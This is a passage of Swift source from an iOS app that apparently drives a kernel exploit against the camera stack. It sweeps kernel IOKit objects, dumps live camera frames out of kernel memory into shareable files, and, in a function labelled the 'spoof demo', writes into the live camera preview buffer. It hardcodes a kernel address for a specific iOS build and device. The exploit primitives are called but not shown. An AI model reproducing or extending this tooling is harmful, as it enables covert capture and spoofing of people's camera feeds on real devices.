    // MARK: - Capture Live Frame (arena survey, object-graph-free)

    private func runCaptureLiveFrame() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered == 0 && waited < 3.0 {
                Thread.sleep(forTimeInterval: 0.1)
                waited += 0.1
            }

            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            let outURL = docs.appendingPathComponent("live_frame.bin")
            let rc = outURL.path.withCString { p in
                ioreg_capture_live_frame(p)
            }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            buffered.append(rc == 0
                ? "Live frame window dumped — share live_frame.bin below for offline 12-bit decode."
                : rc == 1
                ? "No frame-sized live arena this boot — durable negative (see log)."
                : "Capture failed — see log (run Reference Surface first if needed).")

            DispatchQueue.main.async {
                results.fullDumpURLs = [outURL]
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - Paint Preview Green (the spoof demo)

    private func runPaintGreen() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        // Ensure a live stream + a captured preview sid.
        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            // Wait for frames so the callback has captured a preview sid.
            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered == 0 && waited < 3.0 {
                Thread.sleep(forTimeInterval: 0.1)
                waited += 0.1
            }
            // Capture sid + verify pattern under the pin, then RELEASE the
            // pin BEFORE painting. A retained CVPixelBuffer is pulled out of
            // the capture pool: the ISP stops DMA-ing into it and the preview
            // never composites it again, so painting it would be invisible.
            // Unpinned, the buffer stays in the ring and the flip-timed write
            // races the ISP onto a live frame (the noise-tolerant matcher
            // still resolves it — consecutive frames of a scene match ±3).
            let psid: UInt32 = {
                let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
                if let pb = snap.pin {
                    let (_, logU, prefixU) = decodeUserspacePinned(pb: pb)
                    if let prefixU {
                        prefixU.withUnsafeBytes { rb in
                            ioreg_set_verify_pattern(
                                rb.baseAddress?.assumingMemoryBound(to: UInt8.self), rb.count)
                        }
                    }
                    setKernelPlaneOffsets(pb: pb)
                    _ = logU
                }
                return snap.sid
            }()
            ioreg_set_preview_sid(psid)

            let rc = ioreg_paint_preview_green()

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()
            buffered.append(rc == 0
                ? "Painted 64KB green into the preview ring backing — the next preview frame should show a green band."
                : "Paint failed — see log above.")

            DispatchQueue.main.async {
                results.log = buffered
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }

    // MARK: - IOReg Camera Services

    private func runIORegCameraServices() {
        results.oneTapRunning = true
        results.log = []
        results.surfaces = []
        results.fullDumpURLs = []

        // Keep the session stable through the sweep: restarting it here
        // (an earlier UC-freshness attempt) created death/rebirth cycles
        // whose stale objects later panicked the dump. A steady session
        // is enough now that liveness is proven by frames.
        CameraSessionHolder.shared.start()

        DispatchQueue.global(qos: .userInitiated).async {
            try? FileManager.default.removeItem(at: ioregDebugLogURL())

            ioScanLogBuffer = []
            ioreg_set_log_callback { msg in
                guard let msg = msg else { return }
                let line = String(cString: msg)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                appendIoregDebugLine(line)
            }

            // Wait for the pipeline to tear down + reconfigure, polling
            // for the FIRST frame — the freshest possible moment, before
            // freshly created userclients can close again.
            var waited = 0.0
            while CameraSessionHolder.shared.framesDelivered == 0 && waited < 5.0 {
                Thread.sleep(forTimeInterval: 0.1)
                waited += 0.1
            }
            // Hand the preview ring's IOSurfaceID (from the frame
            // callback) to the sweep for kernel-side resolution, pinned
            // so the surface can't be recycled during the sweep.
            let snap = CameraSessionHolder.shared.frameCounter.pinnedFrameSnapshot()
            let psid = snap.sid
            ioreg_set_preview_sid(psid)
            let previewPin = snap.pin
            ioScanLogBufferLock.lock()
            ioScanLogBuffer.append(String(format: "gecko preview surface id: %u (0x%x)", psid, psid))
            ioScanLogBufferLock.unlock()
            let camUp = CameraSessionHolder.shared.isRunning
            let frames = CameraSessionHolder.shared.framesDelivered
            ioScanLogBufferLock.lock()
            if camUp && frames > 0 {
                ioScanLogBuffer.append("gecko capture session: RUNNING, \(frames) frames delivered — CamIn stack live")
            } else if camUp {
                ioScanLogBuffer.append("!! gecko capture session: isRunning but 0 frames — session interrupted (camera held elsewhere?)")
            } else {
                ioScanLogBuffer.append("!! gecko capture session NOT running — expect torn-down stack (all-OSObject vtables)")
            }
            ioScanLogBufferLock.unlock()

            // Auto-anchor (reference-surface anchor proven garbage — 6.34)
            ioreg_set_anchor(0)
            // Definitive CamIn fingerprint target (static kernelcache addr,
            // kMcTable) — makes the sweep header show the real mc_rt.
            ioreg_set_target_metaclass(0xfffffff00a743288)   // 22H20 iPhone14,7 (kc+0x373f288)
            ioScanLogBufferLock.lock()
            ioScanLogBuffer.append("Auto-anchoring via IPC table (live vtable-led IOKit kobjects only)")
            ioScanLogBufferLock.unlock()

            let nodeCallback: ioreg_node_callback_t = { nodePtr in
                guard let nodePtr = nodePtr else { return true }
                let n = nodePtr.pointee
                let cls = withUnsafePointer(to: n.class_name) { ptr in
                    ptr.withMemoryRebound(to: CChar.self, capacity: 64) { String(cString: $0) }
                }
                let line = String(format: "  [d%u] 0x%llx %@ (provider 0x%llx)",
                                  n.depth, n.kaddr, cls, n.provider_kaddr)
                ioScanLogBufferLock.lock()
                ioScanLogBuffer.append(line)
                ioScanLogBufferLock.unlock()
                return true
            }

            let total = withExtendedLifetime(previewPin) { ioreg_find_camera_services(nodeCallback) }

            ioScanLogBufferLock.lock()
            var buffered = ioScanLogBuffer
            ioScanLogBufferLock.unlock()

            // Continuity check: is gecko's session STILL streaming at sweep
            // end? If not, every surface/backing in the probe went stale.
            let endFrames = CameraSessionHolder.shared.framesDelivered
            let interrupted = CameraSessionHolder.shared.interruptionInfo
            buffered.append("gecko frames at sweep end: \(endFrames)\(interrupted.map { " (\($0))" } ?? "")")

            var logLines = buffered
            if total > 0 {
                logLines.append("Found \(total) camera service provider(s).")
            } else if total == 0 {
                logLines.append("No camera services found — cameracaptured may not be running. Open the Camera app once, then retry.")
            } else {
                logLines.append("Discovery failed — exploit not ready or process lookup failed. See log above.")
            }

            DispatchQueue.main.async {
                results.log = logLines
                results.oneTapRunning = false
                results.showResults = true
            }
        }
    }
}

// MARK: - Results sheet (hosted at ContentView's root — NOT in the List row)

// Presented from ContentView so the presentation anchor is a stable root
// view. When this sheet was attached inside the List row, opening it (which
// coincides with results.oneTapRunning flipping false — ProgressViews hiding +
// buttons re-enabling) made the List reuse the row's cell, tearing the
// sheet down ~0.2s after it opened.
struct CameraResultsSheetView: View {
    @ObservedObject var store = CameraResultsStore.shared

    var body: some View {
        NavigationStack {
            List {
                if store.surfaces.isEmpty {
                    Section("Result") {
                        Text("No IOSurface objects found.")
                            .foregroundColor(.secondary)
                    }
                } else {
                    Section("IOSurfaces Found: \(store.surfaces.count)") {
                        ForEach(store.surfaces, id: \.index) { s in
                            VStack(alignment: .leading, spacing: 4) {
                                Text("[\(s.index)] \(s.className)")
                                    .font(.system(.body, design: .monospaced))
                                    .bold()
                                if !s.dims.isEmpty {
                                    Text(s.dims)
                                        .font(.system(.caption, design: .monospaced))
                                }
                                if !s.format.isEmpty {
                                    Text("fmt: \(s.format)")
                                        .font(.system(.caption, design: .monospaced))
                                }
                                Text("kobject: \(s.kobject)")
                                    .font(.system(.caption2, design: .monospaced))
                                    .foregroundColor(.secondary)
                                if !s.backing.isEmpty {
                                    Text("backing: \(s.backing)")
                                        .font(.system(.caption2, design: .monospaced))
                                    .foregroundColor(.secondary)
                                }
                            }
                            .padding(.vertical, 2)
                        }
                    }
                }

                if let img = store.dumpImage, let png = img.pngData() {
                    Section("Preview Dump — 8-bit luma decode") {
                        Image(uiImage: img)
                            .resizable()
                            .aspectRatio(contentMode: .fit)
                            .frame(maxHeight: 320)
                            .clipShape(RoundedRectangle(cornerRadius: 10))
                        ShareLink(item: png, preview: SharePreview("preview_frame.png", image: Image(uiImage: img))) {
                            Label("Share / Save Image", systemImage: "square.and.arrow.up")
                        }
                    }
                }

                if let img2 = store.dumpImage2, let png2 = img2.pngData() {
                    Section("Preview Dump — 12-bit RAW12 luma decode") {
                        Image(uiImage: img2)
                            .resizable()
                            .aspectRatio(contentMode: .fit)
                            .frame(maxHeight: 320)
                            .clipShape(RoundedRectangle(cornerRadius: 10))
                        ShareLink(item: png2, preview: SharePreview("preview_frame_12bit.png", image: Image(uiImage: img2))) {
                            Label("Share / Save Image", systemImage: "square.and.arrow.up")
                        }
                    }
                }

                if let img3 = store.dumpImage3, let png3 = img3.pngData() {
                    Section("Pinned Buffer — userspace decode") {
                        Image(uiImage: img3)
                            .resizable()
                            .aspectRatio(contentMode: .fit)
                            .frame(maxHeight: 320)
                            .clipShape(RoundedRectangle(cornerRadius: 10))
                        ShareLink(item: png3, preview: SharePreview("pinned_frame_userspace.png", image: Image(uiImage: img3))) {
                            Label("Share / Save Image", systemImage: "square.and.arrow.up")
                        }
                    }
                }

                if !store.fullDumpURLs.isEmpty {
                    Section("Full Surface Dump (raw)") {
                        ForEach(store.fullDumpURLs, id: \.self) { url in
                            ShareLink(item: url) {
                                Label("Share \(url.lastPathComponent)", systemImage: "square.and.arrow.up")
                            }
                        }
                    }
                }

                Section("Log") {
                    ForEach(Array(store.log.enumerated()), id: \.offset) { _, line in
                        Text(line)
                            .font(.system(.caption2, design: .monospaced))
                            .foregroundColor(.secondary)
                    }
                }
            }
            .navigationTitle("Camera Surface Scan")
            .toolbar {
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("Copy Log") {
                        UIPasteboard.general.string = store.log.joined(separator: "\n")
                    }
                }
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("Done") { store.showResults = false }
                }
            }
        }
    }
}
